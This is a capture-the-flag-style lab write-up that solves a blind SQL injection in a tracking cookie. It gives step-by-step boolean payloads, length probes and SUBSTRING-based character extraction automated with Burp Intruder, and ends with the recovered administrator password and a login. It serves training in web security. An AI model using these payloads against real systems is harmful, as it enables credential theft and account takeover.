Lab: Blind SQL Injection with Conditional Responses

**Description:**
This lab contains a blind SQL injection vulnerability in the tracking cookie used for analytics. The application performs a SQL query containing the value of the submitted cookie, but the results are not directly returned to the user. Instead, the application displays a "Welcome back" message only if the query returns any rows. To solve the lab, perform a SQL injection attack to extract the administrator password, then log in to their account.

**Tools Used:**
- **BurpSuite** - For intercepting, analyzing HTTP requests, and automating character extraction via Burp Intruder.

---

### Step 1: Verify Blind SQL Injection Vulnerability

I started by testing the tracking cookie (`TrackingId`) with simple boolean conditions to observe how the application responds when a query evaluates to true versus false.

* **Initial Cookie Value:**
  ```text
  TrackingId=fTQ0mZhvU861D4EK
  ```

* **True Condition Payload:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND '1'='1
  ```

  **Result:** The application loaded normally and displayed the `"Welcome back"` message, indicating the condition evaluated to `TRUE`.

  ![True Condition - Welcome Back Message](images/welcome-back-msg.jpg)

* **False Condition Payload:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND '1'='2
  ```

  **Result:** The application loaded, but the `"Welcome back"` message was missing, confirming that the condition evaluated to `FALSE`.

  ![False Condition - No Welcome Back Message](images/no-welcome-back-msg.jpg)

---

### Step 2: Confirm Database Structure

Next, I verified the existence of the `users` table and the `administrator` user within the schema.

* **Table Existence Test:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND (SELECT 'a' FROM users LIMIT 1)='a
  ```

  **Result:** The `"Welcome back"` message appeared, confirming the `users` table exists.

* **Administrator User Test:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND (SELECT 'a' FROM users WHERE username='administrator')='a
  ```

  **Result:** The `"Welcome back"` message appeared, confirming the `administrator` user exists in the `users` table.

---

### Step 3: Determine Password Length

I used the `LENGTH()` function inside a subquery to determine the exact length of the administrator password.

* **Testing Length > 19:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>19)='a
  ```

  **Result:** The `"Welcome back"` message appeared, indicating the password is longer than 19 characters.

* **Testing Length > 20:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>20)='a
  ```

  **Result:** The `"Welcome back"` message did not appear, confirming that the administrator password is exactly **20 characters** long.

---

### Step 4: Extract Password Characters

I used Burp Intruder to systematically extract each character of the password.

* **Target Cookie Payload:**
  ```sql
  TrackingId=fTQ0mZhvU861D4EK' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
  ```

I intercepted a request in Burp Suite and sent it to **Burp Intruder**, setting up a **Cluster Bomb** attack to automate testing the character position index (1 to 20) and the character guess (a-z, 0-9).

![Burp Intruder Setup](images/burp-intruder-cluster-bomb-result.jpg)

The attack successfully exfiltrated the entire password character-by-character:

![Character-by-Character Extraction](images/query-retreiving-char-by-char.jpg)

* **Extracted Password:** `owdsaqjaqo3emwv90o6u`

---

### Step 5: Authenticate as Administrator

Finally, I navigated to the login page and authenticated using the recovered credentials.

* **Login Credentials:**
  * **Username:** administrator
  * **Password:** owdsaqjaqo3emwv90o6u

**Result:** Successfully authenticated as the administrator, solving the lab!

![Lab Solved - Administrator Login](images/lab-solved.jpg)
